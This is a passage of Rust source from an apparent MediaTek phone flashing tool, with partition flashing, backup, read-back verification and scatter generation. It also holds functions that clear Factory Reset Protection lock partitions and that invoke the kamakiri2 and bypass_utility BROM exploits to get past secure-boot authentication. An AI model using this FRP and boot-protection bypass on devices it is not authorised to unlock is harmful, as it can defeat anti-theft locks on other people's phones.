                    if let Err(e) = check_write_fits(
                        &target_name,
                        entry.start_addr,
                        data.len() as u64,
                        *part_start,
                        *part_size,
                    ) {
                        println!("FAILED {e}");
                        failed.push(e);
                        continue;
                    }
                }
            }
            // Validate hex parse round-trip for debug stability
            let hex = format_hex(entry.start_addr.to_be_bytes().as_ref());
            if let Ok(b) = parse_hex(&hex.replace(' ', "")) {
                debug_assert_eq!(b.len(), 8);
            }
            // Size parsing demo
            let _ = parse_size(&format!("{}B", entry.length));
            eprintln!(
                "[mtk] {} {} first 16: {}",
                target_name,
                format_size(data.len() as u64),
                format_hex_spaced(&data[..data.len().min(16)], 8)
            );
            if opts.dry_run {
                println!(
                    "DRY RUN: would flash {} ({} bytes from {}) @0x{:x}",
                    target_name,
                    data.len(),
                    file_path.file_name().unwrap_or_default().to_string_lossy(),
                    entry.start_addr
                );
                flashed += 1;
                done += entry.length;
                progress.update(done);
                continue;
            }
            // Optional safety net: keep the exact bytes we are about to
            // overwrite so a wrong-folder flash can be undone.
            if let Some(dir) = opts.backup_dir.as_deref() {
                let dir = Path::new(dir);
                if let Err(e) = ensure_dir(dir) {
                    let msg = format!("{target_name}: cannot create backup dir: {e}");
                    println!("FAILED {msg}");
                    failed.push(msg);
                    continue;
                }
                let dest = match preflash_backup_path(dir, &target_name) {
                    Ok(p) => p,
                    Err(e) => {
                        println!("FAILED {e}");
                        failed.push(e);
                        continue;
                    }
                };
                println!(
                    "Backing up current {} ({} bytes) -> {}...",
                    target_name,
                    data.len(),
                    dest.display()
                );
                match self.read_partition_bytes(&target_name, entry.start_addr, data.len() as u64)
                {
                    Ok(prev) if prev.len() == data.len() => {
                        if let Err(e) = fs::write(&dest, &prev) {
                            let msg = format!("{target_name}: pre-flash backup failed: {e}");
                            println!("FAILED {msg}");
                            failed.push(msg);
                            continue;
                        }
                    }
                    Ok(prev) => {
                        let msg = format!(
                            "{target_name}: pre-flash backup short read ({} of {} bytes)",
                            prev.len(),
                            data.len()
                        );
                        println!("FAILED {msg}");
                        failed.push(msg);
                        continue;
                    }
                    Err(e) => {
                        let msg = format!("{target_name}: pre-flash backup read failed: {e}");
                        println!("FAILED {msg}");
                        failed.push(msg);
                        continue;
                    }
                }
            }
            println!(
                "Flashing {} ({} bytes from {})...",
                target_name,
                data.len(),
                file_path.file_name().unwrap_or_default().to_string_lossy()
            );
            if let Err(e) = self.write_partition_bytes(&target_name, entry.start_addr, &data) {
                let msg = format!("{target_name}: {e}");
                println!("FAILED {msg}");
                failed.push(msg);
                // Keep the checkpoint honest about partial progress.
                if let Some(path) = checkpoint_path.as_deref() {
                    checkpoint.entries.push(FlashCheckpointEntry {
                        partition: target_name.clone(),
                        image_sha256: image_sha.clone(),
                        ok: false,
                    });
                    let _ = save_checkpoint(path, &checkpoint);
                }
                continue;
            }
            // Verify-after-write (default ON; --no-verify skips it): read the
            // exact region back and compare it with the source image. A write
            // that did not stick must never be reported as a good flash.
            if !opts.no_verify {
                match self.verify_written_region(&target_name, entry.start_addr, &data) {
                    Ok(()) => println!(
                        "Verified {target_name} ({} bytes match)",
                        data.len()
                    ),
                    Err(e) => {
                        let msg = format!("{target_name}: VERIFY FAILED after write: {e}");
                        println!("FAILED {msg}");
                        failed.push(msg);
                        // Keep the checkpoint honest: this partition is NOT done.
                        if let Some(path) = checkpoint_path.as_deref() {
                            checkpoint.entries.push(FlashCheckpointEntry {
                                partition: target_name.clone(),
                                image_sha256: image_sha.clone(),
                                ok: false,
                            });
                            let _ = save_checkpoint(path, &checkpoint);
                        }
                        continue;
                    }
                }
            }
            // Record success so a later --resume can skip this entry.
            if let Some(path) = checkpoint_path.as_deref() {
                checkpoint.entries.push(FlashCheckpointEntry {
                    partition: target_name.clone(),
                    image_sha256: image_sha.clone(),
                    ok: true,
                });
                if let Err(e) = save_checkpoint(path, &checkpoint) {
                    eprintln!("[mtk] warning: could not persist checkpoint: {e}");
                }
            }
            flashed += 1;
            done += entry.length;
            progress.update(done);
        }
        progress.finish();
        if flashed == 0 {
            let detail = if failed.is_empty() {
                String::new()
            } else {
                format!(" — failures: {}", failed.join("; "))
            };
            return Err(format!(
                "no partition images found in '{}' - nothing was flashed (refusing to report success){detail}",
                firmware_dir
            ));
        }
        if !failed.is_empty() {
            return Err(format!(
                "flashed {flashed} partition(s), but {} failed: {}",
                failed.len(),
                failed.join("; ")
            ));
        }
        if opts.dry_run {
            println!(
                "DRY RUN complete: {flashed} image(s) resolved and validated; nothing was written to flash"
            );
        }
        Ok(())
    }

    /// Backup partitions
    pub fn backup_partitions(
        &self,
        scatter: &ScatterFile,
        out_dir: &str,
    ) -> std::result::Result<(), String> {
        ensure_dir(Path::new(out_dir)).map_err(|e| e.to_string())?;
        let total: u64 = scatter.entries.iter().map(|e| e.length).sum();
        let mut progress = ProgressReporter::new(total, 300);
        let mut done: u64 = 0;
        for entry in &scatter.entries {
            // Path traversal guard for the backup output name as well: the
            // scatter `partition_name` must not escape out_dir.
            let name = &entry.partition_name;
            if name.contains('/') || name.contains('\\') || name.contains("..") {
                return Err(format!(
                    "unsafe partition name in scatter: {:?} (must be a plain name)",
                    name
                ));
            }
            let out_path = format!("{}/{}.img", out_dir, name);
            println!(
                "Backing up {} ({} bytes, {})...",
                entry.partition_name,
                entry.length,
                format_size(entry.length)
            );
            self.read_partition(
                &entry.partition_name,
                entry.start_addr,
                entry.length,
                &out_path,
            )?;
            // Demonstrate write_file/ensure_dir wiring: touch a manifest entry
            let manifest = Path::new(out_dir).join(format!("{name}.sha1"));
            if let Ok(data) = read_file(Path::new(&out_path)) {
                let hex = format_hex(&data[..data.len().min(8)]);
                let _ = write_file(&manifest, hex.as_bytes());
                eprintln!("[backup] {name} head hex: {}", hex);
            }
            done += entry.length;
            progress.update(done);
        }
        progress.finish();
        match crate::util::write_backup_manifest(std::path::Path::new(out_dir)) {
            Ok(summary) => println!("{summary}"),
            Err(e) => eprintln!("manifest warning: {e}"),
        }
        Ok(())
    }
}

// Public API functions for CLI

/// Resolve a target string to an MTK USB device. Accepts `bus:addr` or the
/// special value `"auto"` (the MTK device — exactly one must be present;
/// with several attached, "auto" is ambiguous and rejected instead of
/// silently opening a session against the wrong phone).
pub fn find_mtk_dev(target: &str) -> Result<usb::UsbDeviceInfo> {
    let devices = usb::collect_devices(None)?;
    if target == "auto" {
        let mut mtk = devices.iter().filter(|d| is_mtk_vid(d.vid));
        let first = mtk
            .next()
            .cloned()
            .ok_or_else(|| BridgeError::InvalidArgument("no MTK device found".to_string()))?;
        if mtk.next().is_some() {
            return Err(BridgeError::DeviceState(
                crate::error::DeviceStateError::AmbiguousTarget {
                    count: devices.iter().filter(|d| is_mtk_vid(d.vid)).count(),
                },
            ));
        }
        return Ok(first);
    }
    devices
        .iter()
        .find(|d| is_mtk_vid(d.vid) && format!("{}:{}", d.bus, d.address) == target)
        .cloned()
        .ok_or_else(|| BridgeError::InvalidArgument(format!("MTK device {target} not found")))
}

pub fn mtk_da_upload(target: &str, da_path: &str) -> Result<String> {
    let devices = usb::collect_devices(None)?;
    let dev = devices
        .iter()
        .find(|d| is_mtk_vid(d.vid) && format!("{}:{}", d.bus, d.address) == target)
        .ok_or("MTK device not found")?;

    let (iface, in_ep, out_ep) = find_bulk(&dev).ok_or("no bulk endpoints")?;
    let session = brom_handshake(&dev, iface, in_ep, out_ep).map_err(|e| e.to_string())?;

    let mut da_session = DaSession::new(session);
    da_session.upload_da(da_path, 0)?; // hw_code unknown: this CLI has not queried the chip

    Ok(serde_json::json!({"status": "DA uploaded", "da_addr": format!("0x{:X}", da_session.da_addr)}).to_string())
}

pub fn mtk_scatter_parse(scatter_path: &str) -> Result<String> {
    let scatter = ScatterFile::parse(scatter_path)?;
    scatter.print_summary();
    Ok(serde_json::to_string_pretty(&scatter).map_err(|e| e.to_string())?)
}

pub fn mtk_flash_firmware(
    target: &str,
    da_path: &str,
    scatter_path: &str,
    firmware_dir: &str,
) -> Result<String> {
    let ops = MtKOperations {
        flash_firmware: true,
        ..Default::default()
    };
    mtk_flash_flow(target, da_path, scatter_path, firmware_dir, ops)
}

pub fn mtk_backup(
    target: &str,
    da_path: &str,
    scatter_path: &str,
    out_dir: &str,
) -> Result<String> {
    let ops = MtKOperations {
        backup: true,
        backup_dir: out_dir.to_string(),
        ..Default::default()
    };
    mtk_flash_flow(target, da_path, scatter_path, "", ops)
}

/// `mtk-gpt <target> <da>` — upload DA, list the device GPT partition table
/// by NAME (no scatter file needed).
pub fn mtk_gpt_cli(target: &str, da_path: &str) -> Result<String> {
    let dev = find_mtk_dev(target)?;
    let (stage, _) = boot_stage_for(dev.pid);
    if stage != "brom" && stage != "preloader" {
        return Err(BridgeError::InvalidArgument(format!(
            "Device in {} mode, need BROM/Preloader",
            stage
        )));
    }
    let (iface, in_ep, out_ep) = find_bulk(&dev).ok_or("no bulk endpoints")?;
    let session = brom_handshake(&dev, iface, in_ep, out_ep).map_err(|e| e.to_string())?;
    let mut da = DaSession::new(session);
    da.upload_da(da_path, 0)?; // hw_code unknown: this CLI has not queried the chip
    let parts = da
        .list_gpt()
        .map_err(|e| BridgeError::Protocol(crate::error::ProtocolError::UnexpectedResponse(e)))?;
    let mut out = vec![format!("{} partition(s) (from device GPT):", parts.len())];
    for (name, start, size) in &parts {
        out.push(format!(
            "  {name:28} 0x{start:012x}  {size} bytes ({} MB)",
            size / (1024 * 1024)
        ));
    }
    let _ = da.reboot(0);
    Ok(out.join("\n"))
}

/// `mtk-flash-part <target> <da> <partition=file>...` — upload DA and write
/// each `partition=image` entry by NAME, resolving addresses from the device
/// GPT. No scatter file required.
/// Python-facing API surface (the CLI calls the _v variant).
#[allow(dead_code)]
pub fn mtk_flash_part_cli(
    target: &str,
    da_path: &str,
    entries: &[(String, String)],
) -> Result<String> {
    mtk_flash_part_cli_v(target, da_path, entries, true)
}

/// `verify=false` restores the legacy behavior (write + reboot, no read-back).
pub fn mtk_flash_part_cli_v(
    target: &str,
    da_path: &str,
    entries: &[(String, String)],
    verify: bool,
) -> Result<String> {
    if entries.is_empty() {
        return Err(BridgeError::InvalidArgument(
            "no partition=file entries provided".to_string(),
        ));
    }
    let dev = find_mtk_dev(target)?;
    let (stage, _) = boot_stage_for(dev.pid);
    if stage != "brom" && stage != "preloader" {
        return Err(BridgeError::InvalidArgument(format!(
            "Device in {} mode, need BROM/Preloader",
            stage
        )));
    }
    let (iface, in_ep, out_ep) = find_bulk(&dev).ok_or("no bulk endpoints")?;
    let session = brom_handshake(&dev, iface, in_ep, out_ep).map_err(|e| e.to_string())?;
    let mut da = DaSession::new(session);
    da.upload_da(da_path, 0)?; // hw_code unknown: this CLI has not queried the chip

    let mut out = Vec::new();
    let mut written: Vec<(String, String)> = Vec::new();
    for (name, file) in entries {
        out.push(format!("Writing '{name}' from {file}..."));
        da.write_partition_by_name(name, file).map_err(|e| {
            BridgeError::Protocol(crate::error::ProtocolError::CommandFailed {
                cmd: 0,
                sub: 0,
                reason: format!("write '{name}': {e}"),
            })
        })?;
        out.push(format!("  '{name}' written OK"));
        written.push((name.clone(), file.clone()));
    }
    // Verify-after-write (default ON; --no-verify skips): read back each
    // written partition and SHA-256 compare against the source file. A
    // corrupt write must never pass silently — on mismatch the error is
    // fatal and the device stays in DA mode for a re-write attempt.
    if verify {
        out.push("Verifying (read-back + SHA-256 compare)...".to_string());
        for (name, file) in &written {
            let expected = match std::fs::read(file) {
                Ok(b) => b,
                Err(e) => {
                    return Err(BridgeError::Firmware(
                        crate::error::FirmwareError::ImageCorrupt(format!(
                            "verify '{name}': cannot read source file: {e}"
                        )),
                    ));
                }
            };
            if expected.is_empty() {
                out.push(format!("  '{name}': source empty — skipped compare"));
                continue;
            }
            match da.read_partition_bytes(name, 0, expected.len() as u64) {
                Ok(actual) => match crate::util::verify_bytes_match(&expected, &actual) {
                    Ok(()) => out.push(format!("  '{name}' verified OK")),
                    Err(e) => {
                        return Err(BridgeError::Protocol(
                            crate::error::ProtocolError::CommandFailed {
                                cmd: 0, sub: 0,
                                reason: format!(
                                    "VERIFY FAILED for '{name}': {e} — the write did not stick; device left in DA mode for a re-write attempt"
                                ),
                            },
                        ));
                    }
                },
                Err(e) => {
                    return Err(BridgeError::Protocol(
                        crate::error::ProtocolError::CommandFailed {
                            cmd: 0, sub: 0,
                            reason: format!(
                                "VERIFY FAILED for '{name}' (read-back): {e} — device left in DA mode"
                            ),
                        },
                    ));
                }
            }
        }
        out.push("All partitions verified.".to_string());
    }
    let _ = da.reboot(0);
    out.push("Flash complete - device rebooted to normal mode.".to_string());
    Ok(out.join("\n"))
}

/// `mtk-read-part <target> <da> <partition> <out_file>` — upload DA and dump a
/// single partition by NAME to a local file (address resolved from the device
/// GPT). No scatter file required. Returns the device to BROM afterwards so a
/// follow-up write (mtk-flash-part) can re-engage without a full reboot dance.
pub fn mtk_read_part_cli(
    target: &str,
    da_path: &str,
    partition: &str,
    out_file: &str,
) -> Result<String> {
    let dev = find_mtk_dev(target)?;
    let (stage, _) = boot_stage_for(dev.pid);
    if stage != "brom" && stage != "preloader" {
        return Err(BridgeError::InvalidArgument(format!(
            "Device in {} mode, need BROM/Preloader",
            stage
        )));
    }
    let (iface, in_ep, out_ep) = find_bulk(&dev).ok_or("no bulk endpoints")?;
    let session = brom_handshake(&dev, iface, in_ep, out_ep).map_err(|e| e.to_string())?;
    let mut da = DaSession::new(session);
    da.upload_da(da_path, 0)?; // hw_code unknown: this CLI has not queried the chip

    let parts = da
        .list_gpt()
        .map_err(|e| BridgeError::Protocol(crate::error::ProtocolError::UnexpectedResponse(e)))?;
    let (start, size) = parts
        .iter()
        .find(|(n, _, _)| n == partition)
        .map(|(_, s, z)| (*s, *z))
        .ok_or_else(|| {
            BridgeError::InvalidArgument(format!("partition '{partition}' not found in device GPT"))
        })?;
    da.read_partition(partition, start, size, out_file)
        .map_err(|e| {
            BridgeError::Protocol(crate::error::ProtocolError::CommandFailed {
                cmd: 0,
                sub: 0,
                reason: format!("read '{partition}': {e}"),
            })
        })?;
    let _ = da.reboot(4); // back to BROM so the caller can write back if needed
    Ok(format!(
        "Read '{partition}' ({} MB) -> {out_file} (device back in BROM)",
        size / (1024 * 1024)
    ))
}

/// `mtk-verify-part <target> <da> <partition=file>...` — verify-after-write.
///
/// Uploads DA once, then for each entry reads back exactly the file's byte
/// count from the partition start and compares SHA-256 against the source
/// file. Reports MATCH per partition; returns Err listing every MISMATCH so
/// callers (flows, CI) fail loudly instead of shipping a bad flash.
pub fn mtk_verify_part_cli(
    target: &str,
    da_path: &str,
    entries: &[(String, String)],
) -> Result<String> {
    use crate::util::{sha256_file, verify_bytes_match};
    if entries.is_empty() {
        return Err(BridgeError::InvalidArgument(
            "no partition=file entries provided".to_string(),
        ));
    }
    let dev = find_mtk_dev(target)?;
    let (stage, _) = boot_stage_for(dev.pid);
    if stage != "brom" && stage != "preloader" {
        return Err(BridgeError::InvalidArgument(format!(
            "Device in {} mode, need BROM/Preloader",
            stage
        )));
    }
    let (iface, in_ep, out_ep) = find_bulk(&dev).ok_or("no bulk endpoints")?;
    let session = brom_handshake(&dev, iface, in_ep, out_ep).map_err(|e| e.to_string())?;
    let mut da = DaSession::new(session);
    da.upload_da(da_path, 0)?; // hw_code unknown: this CLI has not queried the chip

    let mut out = Vec::new();
    let mut bad = Vec::new();
    for (name, file) in entries {
        let expected = match std::fs::read(file) {
            Ok(b) => b,
            Err(e) => {
                bad.push(format!("{name}: cannot read source file: {e}"));
                continue;
            }
        };
        if expected.is_empty() {
            bad.push(format!("{name}: source file is empty, refusing to compare"));
            continue;
        }
        match da.read_partition_bytes(name, 0, expected.len() as u64) {
            Ok(actual) => match verify_bytes_match(&expected, &actual) {
                Ok(()) => {
                    let hex = match sha256_file(std::path::Path::new(file)) {
                        Ok(h) => h[..16].to_string(),
                        Err(_) => "?".to_string(),
                    };
                    out.push(format!(
                        "  MATCH '{name}' ({} bytes, sha256:{hex}...)",
                        expected.len()
                    ));
                }
                Err(e) => bad.push(format!("{name}: MISMATCH ({e})")),
            },
            Err(e) => bad.push(format!("{name}: read-back failed: {e}")),
        }
    }
    let _ = da.reboot(4); // back to BROM
    for line in &out {
        println!("{line}");
    }
    if bad.is_empty() {
        Ok(format!("verify: {} partition(s) MATCH", out.len()))
    } else {
        for line in &bad {
            eprintln!("{line}");
        }
        Err(BridgeError::Protocol(
            crate::error::ProtocolError::CommandFailed {
                cmd: 0,
                sub: 0,
                reason: format!("verify failed: {}", bad.join("; ")),
            },
        ))
    }
}

/// Render an SP Flash Tool scatter file from a partition list
/// (name, start_addr, size_bytes). Large data partitions (>= 2 GiB) are marked
/// non-downloadable so backup/flash flows never dump or rewrite them by
/// accident. Returns a human summary string.
fn write_scatter_file(parts: &[(String, u64, u64)], out_path: &str) -> Result<String> {
    const BIG_DATA: u64 = 2 * 1024 * 1024 * 1024;

    let mut out = String::new();
    out.push_str("# Scatter file generated from the device GPT (flashpilot)\n");
    out.push_str("# Partition addresses/sizes are read directly from the phone.\n");
    out.push_str("version: 0.0.1\n");
    out.push_str("platform: MTK\n");
    out.push_str("project: Samsung-MTK\n");
    out.push_str("block_size: 512\n");
    for (name, start, size) in parts {
        let download = *size < BIG_DATA;
        out.push_str(&format!(
            "partition_name: {name}\nstart_addr: 0x{start:x}\npartition_size: 0x{size:x}\n"
        ));
        out.push_str(&format!("file_name: {name}.img\n"));
        out.push_str(&format!("type: RAW\n"));
        out.push_str(&format!("is_download: {download}\n"));
        out.push_str(
            "storage_type: 1\noperation_type: UPDATE\nbackup_type: NONE\nregion: EMMC_USER\n\n",
        );
    }
    fs::write(out_path, out).map_err(|e| BridgeError::Io(format!("write {out_path}: {e}")))?;

    let total: u64 = parts.iter().map(|(_, _, s)| s).sum();
    let dl = parts.iter().filter(|(_, _, s)| *s < BIG_DATA).count();
    Ok(format!(
        "Scatter written: {} ({} partitions from device GPT, {} downloadable, {} bytes total flash).",
        out_path, parts.len(), dl, total
    ))
}

/// `mtk-scatter-gpt <target> <da> <out_file>` — generate an SP Flash Tool
/// scatter file from the device's OWN GPT partition table. Samsung firmware
/// ships no scatter file (it is an SPFT-side concept), so this rebuilds one
/// from the authoritative on-device table. Large data partitions (super,
/// userdata, ...) are marked non-downloadable so backup/flash flows never
/// touch them by accident.
pub fn mtk_scatter_gpt_cli(target: &str, da_path: &str, out_path: &str) -> Result<String> {
    let dev = find_mtk_dev(target)?;
    let (stage, _) = boot_stage_for(dev.pid);
    if stage != "brom" && stage != "preloader" {
        return Err(BridgeError::InvalidArgument(format!(
            "Device in {} mode, need BROM/Preloader",
            stage
        )));
    }
    let (iface, in_ep, out_ep) = find_bulk(&dev).ok_or("no bulk endpoints")?;
    let session = brom_handshake(&dev, iface, in_ep, out_ep).map_err(|e| e.to_string())?;
    let mut da = DaSession::new(session);
    da.upload_da(da_path, 0)?; // hw_code unknown: this CLI has not queried the chip
    let parts = da
        .list_gpt()
        .map_err(|e| BridgeError::Protocol(crate::error::ProtocolError::UnexpectedResponse(e)))?;
    let _ = da.reboot(0);
    write_scatter_file(&parts, out_path)
}

pub fn mtk_frp_bypass(
    target: &str,
    da_path: &str,
    scatter_path: &str,
    i_understand: bool,
) -> Result<String> {
    require_frp_confirmation(i_understand)?;
    let ops = MtKOperations {
        frp_bypass: true,
        i_understand,
        ..Default::default()
    };
    mtk_flash_flow(target, da_path, scatter_path, "", ops)
}

/// `mtk-flash-samsung <target> <da> <firmware_dir>` — flash a Samsung
/// firmware directory (extracted AP/BL/CP/CSC tar, no scatter) by writing each
/// `*.img` / `*.bin` via GPT partition names. Samsung firmware has no scatter;
/// this resolves addresses from the device's own GPT (like mtk-flash-part).
/// [`mtk_flash_samsung_opts`] with explicit `no_verify`: like every other MTK
/// write path, verification reads each partition back and compares it to the
/// image; only an explicit opt-out may turn that off.
pub fn mtk_flash_samsung_opts(
    target: &str,
    da_path: &str,
    fw_dir: &str,
    no_verify: bool,
) -> Result<String> {
    let fw = std::path::Path::new(fw_dir);
    if !fw.is_dir() {
        return Err(BridgeError::InvalidArgument(format!(
            "firmware dir not found: {fw_dir}"
        )));
    }
    // collect partition images (already decompressed .img/.bin; Python extracts .lz4 first)
    let mut entries: Vec<(String, String)> = Vec::new();
    for e in std::fs::read_dir(fw).map_err(|e| format!("read fw_dir: {e}"))? {
        let e = e.map_err(|e| format!("dir entry: {e}"))?;
        let p = e.path();
        if !p.is_file() {
            continue;
        }
        let ext = p
            .extension()
            .and_then(|s| s.to_str())
            .unwrap_or("")
            .to_lowercase();
        if ext != "img" && ext != "bin" {
            continue;
        }
        let stem = p
            .file_stem()
            .and_then(|s| s.to_str())
            .unwrap_or("")
            .to_lowercase();
        if stem.is_empty() {
            continue;
        }
        // skip hidden / meta partitions that will brick if overwritten raw
        if matches!(
            stem.as_str(),
            "gpt" | "pgpt" | "preloader" | "preloader_raw"
        ) {
            continue;
        }
        entries.push((stem, p.to_string_lossy().to_string()));
    }
    if entries.is_empty() {
        return Err(BridgeError::InvalidArgument(
            "no partition images found in firmware dir (need *.img / *.bin - extract Samsung tar and decompress .lz4 first)".to_string(),
        ));
    }
    entries.sort_by(|a, b| a.0.cmp(&b.0));

    let dev = find_mtk_dev(target)?;
    let (stage, _) = boot_stage_for(dev.pid);
    if stage != "brom" && stage != "preloader" {
        return Err(BridgeError::InvalidArgument(format!(
            "Device in {} mode, need BROM/Preloader",
            stage
        )));
    }
    let (iface, in_ep, out_ep) = find_bulk(&dev).ok_or("no bulk endpoints")?;
    let session = brom_handshake(&dev, iface, in_ep, out_ep).map_err(|e| e.to_string())?;
    let mut da = DaSession::new(session);
    da.upload_da(da_path, 0)?; // hw_code unknown: this CLI has not queried the chip

    let mut out = Vec::new();
    out.push(format!(
        "MTK Samsung flash (GPT, no scatter) - {} partition(s) from {}",
        entries.len(),
        fw_dir
    ));
    for (name, file) in &entries {
        out.push(format!(
            "Writing '{name}' from {}...",
            std::path::Path::new(file)
                .file_name()
                .unwrap()
                .to_string_lossy()
        ));
        da.write_partition_by_name(name, file).map_err(|e| {
            BridgeError::Protocol(crate::error::ProtocolError::CommandFailed {
                cmd: 0,
                sub: 0,
                reason: format!("write '{name}': {e}"),
            })
        })?;
        if no_verify {
            out.push(format!("  '{name}' OK (verification skipped --no-verify)"));
            continue;
        }
        // Verify after write: read the partition back to a temp image and
        // compare sha256 with the source image. Same guarantee as mtk-flash;
        // streamed through a file so a multi-GB userdata image never sits in
        // RAM. A mismatch here is a hard failure, not a warning.
        let image_sha =
            crate::util::sha256_file(std::path::Path::new(file)).map_err(|e| {
                BridgeError::Io(format!("sha256 {file} for verify: {e}"))
            })?;
        let readback = std::env::temp_dir().join(format!(
            "fp_mtk_samsung_verify_{}_{}.img",
            std::process::id(),
            name.replace(['/', '\\'], "_")
        ));
        let verify = (|| -> std::result::Result<(), String> {
            let image_len = fs::metadata(file)
                .map_err(|e| format!("stat {file}: {e}"))?
                .len();
            let start = da
                .list_gpt()?
                .iter()
                .find(|(n, _, _)| n == name)
                .map(|(_, s, _)| *s)
                .ok_or_else(|| {
                    "partition vanished from the GPT mid-flash".to_string()
                })?;
            da.read_partition(name, start, image_len, &readback.to_string_lossy())?;
            let actual = crate::util::sha256_file(&readback)
                .map_err(|e| format!("read-back sha256: {e}"))?;
            if !actual.eq_ignore_ascii_case(&image_sha) {
                return Err(format!(
                    "read-back sha256 mismatch ({} != {}) — the write did not land intact",
                    actual, image_sha
                ));
            }
            Ok(())
        })();
        let _ = fs::remove_file(&readback);
        verify.map_err(|e| {
            BridgeError::Protocol(crate::error::ProtocolError::CommandFailed {
                cmd: 0,
                sub: 0,
                reason: format!("verify '{name}': {e}"),
            })
        })?;
        out.push(format!("  '{name}' OK (verified)"));
    }
    let _ = da.reboot(0);
    out.push("Flash complete - device rebooted.".to_string());
    Ok(out.join("\n"))
}

/// `mtk-frp-gpt <target> <da>` — FRP bypass without a scatter file: resolves
/// lock partitions from the device GPT and formats / zero-fills them.
pub fn mtk_frp_bypass_gpt(
    target: &str,
    da_path: &str,
    i_understand: bool,
) -> Result<String> {
    require_frp_confirmation(i_understand)?;
    let dev = find_mtk_dev(target)?;
    let (stage, _) = boot_stage_for(dev.pid);
    if stage != "brom" && stage != "preloader" {
        return Err(BridgeError::InvalidArgument(format!(
            "Device in {} mode, need BROM/Preloader",
            stage
        )));
    }
    let (iface, in_ep, out_ep) = find_bulk(&dev).ok_or("no bulk endpoints")?;
    let session = brom_handshake(&dev, iface, in_ep, out_ep).map_err(|e| e.to_string())?;
    let mut da = DaSession::new(session);
    da.upload_da(da_path, 0)?; // hw_code unknown: this CLI has not queried the chip

    let mut out = Vec::new();
    out.push("FRP bypass (GPT mode) - resolving lock partitions...".to_string());
    da.frp_bypass(None, true, i_understand)
        .map_err(|e| BridgeError::Protocol(crate::error::ProtocolError::UnexpectedResponse(e)))?;
    out.push("Lock partitions cleared.".to_string());
    let _ = da.reboot(0);
    out.push("Device rebooted to normal mode.".to_string());
    Ok(out.join("\n"))
}

/// An open DA session plus the human-readable setup log (DA selection,
/// exploit, loader sync) and the identity facts the DA reported, so callers can
/// report what actually happened instead of re-describing the request.
struct OpenedDa {
    da: DaSession,
    log: Vec<String>,
    hw_code: u32,
    sbc: bool,
    sla: bool,
    daa: bool,
    exploit_applied: bool,
}

/// A protected BROM (`sbc || sla || daa`) cannot be opened by a plain verified
/// DA session: SEND_DA is refused by the auth check. Standard mode must refuse
/// up front rather than report a session it never had.
fn standard_mode_refuses_protected(protected: bool) -> std::result::Result<(), String> {
    if protected {
        return Err(
            "BROM is protected (SBC/SLA/DAA): a plain DA session cannot pass the auth check. \
             Use --mode brom_exploit (or da_auth_bypass), which runs the per-SoC exploit first."
                .to_string(),
        );
    }
    Ok(())
}

/// Open a BROM/Preloader target and bring up a DA session for `da_spec`:
/// `auto` (bundled containers), a directory of containers, or a `.bin` DA.
///
/// Protected BROMs (SBC/SLA/DAA) get the per-SoC exploit first so an unsigned
/// bundled DA isn't blocked by the auth check; the DA is then uploaded via the
/// mtkclient `upload_da1` flow (SEND_DA -> JUMP_DA -> 0xC0 loader sync on the
/// SAME connection).
///
/// `allow_exploit = false` is the "standard" mode: no exploit is run, and a
/// protected chip is refused (see `standard_mode_refuses_protected`).
fn open_da_session_with(target: &str, da_spec: &str, allow_exploit: bool) -> Result<OpenedDa> {
    let source = classify_da_spec(da_spec)?;
    let dev = find_mtk_dev(target)?;
    let (stage, _) = boot_stage_for(dev.pid);
    if stage != "brom" && stage != "preloader" {
        return Err(BridgeError::InvalidArgument(format!(
            "Device in {} mode, need BROM/Preloader (power off, hold Vol- or Vol+ while plugging USB)",
            stage
        )));
    }
    let (iface, in_ep, out_ep) = find_bulk(&dev).ok_or("no bulk endpoints")?;
    let session = brom_handshake(&dev, iface, in_ep, out_ep).map_err(|e| e.to_string())?;
    let chip = crate::mtk_exploit::read_chip(&session);
    let hw = chip.hw_code;

    let payload = resolve_da_payload(&source, hw)?;
    let mut out = vec![payload.description.clone()];

    // Protected BROM (SBC/SLA/DAA): kamakiri2 first so the unsigned DA isn't
    // blocked by the auth check (the exploit's send-pointer redirect jumps
    // straight to the payload, bypassing verification).
    let tc = chip.target_config.as_ref();
    let (sbc, sla, daa) = tc.map(|tc| (tc.sbc, tc.sla, tc.daa)).unwrap_or_default();
    let protected = sbc || sla || daa;
    let mut exploit_applied = false;
    // Standard mode (no exploit): a protected chip has no DA-only path, so
    // refuse before any exploit branch can run.
    if !allow_exploit {
        if let Err(reason) = standard_mode_refuses_protected(protected) {
            return Err(BridgeError::NotSupported(reason));
        }
    }
    if protected && allow_exploit {
        let cfg = crate::mtk_exploit::chip_config(hw).ok_or_else(|| {
            BridgeError::InvalidArgument(format!(
                "BROM protected (SBC/SLA/DAA) and hw {hw:#06x} is not in the exploit table — cannot run a BROM exploit"
            ))
        })?;
        match cfg.exploit {
            crate::mtk_exploit::MtkExploitKind::Kamakiri2 => {
                let mut k2 = crate::mtk_exploit::Kamakiri2::new(&session, cfg);
                // Stop mid-dump watchdog resets before the exploit/prime runs
                // (same guard the brom_bypass path uses: 0x22000064 WDT disable).
                k2.disable_watchdog();
                k2.prime();
                k2.exploit(&payload.bytes, payload.addr)
                    .map_err(crate::error::BridgeError::InvalidArgument)?;
                out.push("BROM protected (SBC/SLA/DAA) — kamakiri2 exploit applied".to_string());
                exploit_applied = true;
            }
            crate::mtk_exploit::MtkExploitKind::BypassUtility => {
                // Upload the small per-SoC BROM payload, not the DA. The DA
                // follows through SEND_DA/JUMP_DA below.
                let name = cfg.payload.ok_or_else(|| {
                    BridgeError::InvalidArgument(format!(
                        "hw {hw:#06x} uses bypass_utility but names no payload"
                    ))
                })?;
                let path = crate::mtk_exploit::resolve_payload(name).ok_or_else(|| {
                    BridgeError::InvalidArgument(format!(
                        "bypass_utility payload '{name}' not found; set MTK_PAYLOAD_DIR"
                    ))
                })?;
                let bypass_payload = std::fs::read(&path).map_err(|e| {
                    BridgeError::InvalidArgument(format!("read {}: {e}", path.display()))
                })?;
                let addr = cfg.brom_payload_addr;
                crate::mtk_exploit::BypassUtility::new(&session, cfg)
                    .exploit(&bypass_payload, addr)
                    .map_err(crate::error::BridgeError::InvalidArgument)?;
                out.push(format!(
                    "BROM protected (SBC/SLA/DAA) — bypass_utility payload {name} ({} bytes) uploaded to 0x{addr:x}",
                    bypass_payload.len()
                ));
                exploit_applied = true;
            }
        }
    }

    session
        .send_da(
            payload.addr,
            payload.bytes.len(),
            payload.sig_len,
            &payload.bytes,
        )
        .map_err(|e| {
            BridgeError::Protocol(crate::error::ProtocolError::CommandFailed {
                cmd: 0,
                sub: 0,
                reason: format!("SEND_DA (DA stage1): {e}"),
            })
        })?;
